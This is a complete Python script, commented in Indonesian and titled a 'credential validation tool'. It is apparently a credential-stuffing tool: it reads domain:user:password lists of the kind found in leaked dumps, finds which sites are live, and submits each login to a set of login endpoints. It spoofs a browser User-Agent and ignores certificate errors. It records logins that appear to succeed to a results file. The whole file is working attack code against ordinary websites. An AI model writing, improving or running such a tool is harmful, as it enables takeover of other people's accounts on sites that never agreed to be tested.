import os
import sys
import requests
import csv
import pandas as pd
from urllib.parse import urlparse
import time
from concurrent.futures import ThreadPoolExecutor
from tqdm import tqdm
import re

class CredentialValidator:
    def __init__(self):
        self.valid_entries = []
        self.invalid_entries = []
        self.login_endpoints = []
        self.valid_credentials = []
        self.timeout = 5  # timeout dalam detik
        
    def load_login_endpoints(self, endpoints_file):
        """Memuat endpoint login dari file."""
        try:
            with open(endpoints_file, 'r') as f:
                self.login_endpoints = [line.strip() for line in f.readlines() if line.strip()]
            print(f"Berhasil memuat {len(self.login_endpoints)} endpoint login.")
            return True
        except Exception as e:
            print(f"Gagal memuat endpoint login: {e}")
            return False
            
    def parse_input_file(self, input_file):
        """Memproses file input berdasarkan ekstensinya."""
        file_ext = os.path.splitext(input_file)[1].lower()
        
        if file_ext == '.txt':
            return self._parse_txt_file(input_file)
        elif file_ext == '.csv':
            return self._parse_csv_file(input_file)
        elif file_ext in ['.xlsx', '.xls']:
            return self._parse_excel_file(input_file)
        else:
            print(f"Format file tidak didukung: {file_ext}")
            return False
            
    def _parse_txt_file(self, input_file):
        """Memproses file .txt dengan format domain:user:password per baris."""
        try:
            with open(input_file, 'r') as f:
                lines = f.readlines()
                
            for line_num, line in enumerate(lines, 1):
                line = line.strip()
                if not line or line.startswith('#'):
                    continue
                    
                parts = line.split(':')
                if len(parts) >= 3:
                    domain = parts[0]
                    user = parts[1]
                    password = ':'.join(parts[2:])  # Jika password mengandung karakter ':'
                    self.valid_entries.append({
                        'domain': domain,
                        'user': user,
                        'password': password
                    })
                else:
                    print(f"Format tidak valid pada baris {line_num}: {line}")
                    self.invalid_entries.append(line)
                    
            return True
        except Exception as e:
            print(f"Gagal memproses file txt: {e}")
            return False
            
    def _parse_csv_file(self, input_file):
        """Memproses file .csv dengan kolom: domain,user,password."""
        try:
            with open(input_file, 'r', newline='') as f:
                reader = csv.reader(f)
                header = next(reader, None)
                
                # Memeriksa apakah header ada dan memiliki kolom yang diperlukan
                if not header or len(header) < 3:
                    # Coba tanpa header
                    f.seek(0)
                    reader = csv.reader(f)
                
                for row_num, row in enumerate(reader, 1):
                    if len(row) >= 3:
                        self.valid_entries.append({
                            'domain': row[0],
                            'user': row[1],
                            'password': row[2]
                        })
                    else:
                        print(f"Format tidak valid pada baris {row_num}: {row}")
                        self.invalid_entries.append(','.join(row))
                
            return True
        except Exception as e:
            print(f"Gagal memproses file CSV: {e}")
            return False
            
    def _parse_excel_file(self, input_file):
        """Memproses file .xlsx, sheet pertama dengan kolom: domain,user,password."""
        try:
            df = pd.read_excel(input_file, sheet_name=0)
            
            # Memeriksa apakah DataFrame memiliki kolom yang diperlukan
            if len(df.columns) < 3:
                print("File Excel tidak memiliki cukup kolom.")
                return False
                
            for index, row in df.iterrows():
                try:
                    self.valid_entries.append({
                        'domain': str(row[0]),
                        'user': str(row[1]),
                        'password': str(row[2])
                    })
                except:
                    print(f"Format tidak valid pada baris {index + 2}")
                    self.invalid_entries.append(f"Baris {index + 2}")
                    
            return True
        except Exception as e:
            print(f"Gagal memproses file Excel: {e}")
            return False
    
    def normalize_domain(self, domain):
        """Menormalkan format domain."""
        if not domain.startswith(('http://', 'https://')):
            return f"http://{domain}"
        return domain
        
    def check_domain_status(self, entry):
        """Memeriksa apakah domain aktif dengan menguji status HTTP."""
        domain = entry['domain']
        
        # Normalkan domain
        normalized_domain = self.normalize_domain(domain)
        
        protocols = []
        if normalized_domain.startswith('http://'):
            protocols = ['http://', 'https://']
        else:
            protocols = ['https://', 'http://']
            
        domain_base = urlparse(normalized_domain).netloc
        if not domain_base:
            domain_base = urlparse(normalized_domain).path.split('/')[0]
        
        for protocol in protocols:
            try:
                url = f"{protocol}{domain_base}"
                response = requests.get(url, timeout=self.timeout, allow_redirects=True, 
                                      verify=False)
                if response.status_code == 200:
                    entry['working_domain'] = url
                    entry['status_code'] = response.status_code
                    return True
            except Exception:
                continue
                
        return False
        
    def test_credential(self, entry, endpoint):
        """Menguji kredensial pada endpoint login tertentu."""
        domain = entry['working_domain']
        user = entry['user']
        password = entry['password']
        
        login_url = f"{domain}/{endpoint.lstrip('/')}"
        
        try:
            # Percobaan otentikasi dasar dengan data formulir
            payload = {
                'username': user, 
                'user': user,
                'email': user,
                'login': user,
                'password': password,
                'pass': password
            }
            
            headers = {
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36'
            }
            
            response = requests.post(login_url, data=payload, headers=headers, 
                                   timeout=self.timeout, allow_redirects=True,
                                   verify=False)
            
            # Indikator keberhasilan dasar - ini disederhanakan dan mungkin perlu perbaikan
            # berdasarkan perilaku website tertentu
            if response.status_code == 200 and any(success_term in response.text.lower() 
                                                for success_term in ['welcome', 'dashboard', 'profile', 'logout', 'account', 'beranda', 'profil', 'keluar', 'akun']):
                return {
                    'domain': entry['domain'],
                    'working_domain': domain,
                    'user': user,
                    'password': password,
                    'endpoint': endpoint,
                    'login_url': login_url,
                    'status_code': response.status_code
                }
        except Exception:
            pass
            
        return None
    
    def validate_credentials(self):
        """Memvalidasi kredensial pada endpoint login."""
        print("\nMemeriksa status domain...")
        alive_domains = []
        
        # Memeriksa status domain
        for entry in tqdm(self.valid_entries, desc="Memeriksa domain"):
            if self.check_domain_status(entry):
                alive_domains.append(entry)
        
        print(f"\nDitemukan {len(alive_domains)} domain aktif dari {len(self.valid_entries)} entri valid")
        
        if not alive_domains:
            return
            
        print("\nMenguji kredensial pada endpoint login...")
        with ThreadPoolExecutor(max_workers=10) as executor:
            for entry in tqdm(alive_domains, desc="Menguji kredensial"):
                for endpoint in self.login_endpoints:
                    result = executor.submit(self.test_credential, entry, endpoint)
                    credential = result.result()
                    if credential:
                        self.valid_credentials.append(credential)
                        print(f"\nKredensial valid ditemukan: {credential['domain']} - {credential['user']}:{credential['password']} pada {credential['endpoint']}")
                        # Hentikan iterasi karena sudah menemukan endpoint yang valid
                        break
        
    def save_results(self, output_file):
        """Menyimpan kredensial valid ke file output."""
        if not self.valid_credentials:
            print("\nTidak ditemukan kredensial valid.")
            return
            
        file_ext = os.path.splitext(output_file)[1].lower()
        
        try:
            if file_ext == '.txt':
                with open(output_file, 'w') as f:
                    f.write(f"# Kredensial Valid ({len(self.valid_credentials)})\n")
                    f.write("# Format: domain | working_domain | user | password | endpoint | login_url | status_code\n\n")
                    
                    for cred in self.valid_credentials:
                        f.write(f"{cred['domain']}|{cred['working_domain']}|{cred['user']}|{cred['password']}|{cred['endpoint']}|{cred['login_url']}|{cred['status_code']}\n")
                        
            elif file_ext == '.csv':
                with open(output_file, 'w', newline='') as f:
                    writer = csv.writer(f)
                    writer.writerow(['domain', 'working_domain', 'user', 'password', 'endpoint', 'login_url', 'status_code'])
                    
                    for cred in self.valid_credentials:
                        writer.writerow([
                            cred['domain'], 
                            cred['working_domain'],
                            cred['user'],
                            cred['password'],
                            cred['endpoint'],
                            cred['login_url'],
                            cred['status_code']
                        ])
            else:
                print(f"Format output tidak didukung: {file_ext}")
                return False
                
            print(f"\nHasil disimpan ke {output_file}")
            return True
        except Exception as e:
            print(f"Gagal menyimpan hasil: {e}")
            return False

def main():
    print("=" * 60)
    print("ALAT VALIDASI KREDENSIAL")
    print("=" * 60)
    
    validator = CredentialValidator()
    
    # File input
    while True:
        input_file = input("\nMasukkan path file input (.txt, .csv, .xlsx): ")
        if not os.path.exists(input_file):
            print("File tidak ditemukan. Silakan coba lagi.")
            continue
            
        file_ext = os.path.splitext(input_file)[1].lower()
        if file_ext not in ['.txt', '.csv', '.xlsx', '.xls']:
            print("Format file tidak didukung. Gunakan file .txt, .csv, atau .xlsx.")
            continue
            
        if validator.parse_input_file(input_file):
            break
    
    print(f"\nBerhasil memproses {len(validator.valid_entries)} entri valid.")
    print(f"Melewati {len(validator.invalid_entries)} entri tidak valid.")
    
    # File endpoint login - gunakan file default langsung
    default_file = os.path.join(os.path.dirname(os.path.abspath(__file__)), "penanda_login.txt")
    if os.path.exists(default_file):
        print(f"\nMenggunakan file endpoint login: {default_file}")
        validator.load_login_endpoints(default_file)
    else:
        print("\nERROR: File endpoint login tidak ditemukan!")
        print("Pastikan file 'penanda_login.txt' berada di folder yang sama dengan script.")
        print("Keluar dari program.")
        sys.exit(1)
    
    # File output
    while True:
        output_file = input("\nMasukkan path file output (.txt atau .csv): ")
        file_ext = os.path.splitext(output_file)[1].lower()
        if file_ext not in ['.txt', '.csv']:
            print("Format output tidak didukung. Gunakan ekstensi .txt atau .csv.")
            continue
        break
    
    # Jalankan validasi
    validator.validate_credentials()
    
    # Simpan hasil
    validator.save_results(output_file)
    
    print("\nValidasi kredensial selesai.")

if __name__ == "__main__":
    # Nonaktifkan peringatan SSL
    import warnings
    from urllib3.exceptions import InsecureRequestWarning
    warnings.simplefilter('ignore', InsecureRequestWarning)
    
    try:
        main()
    except KeyboardInterrupt:
        print("\nOperasi dibatalkan oleh pengguna.")
    except Exception as e:
        print(f"\nTerjadi kesalahan: {e}")
    finally:
        print("\nKeluar...")
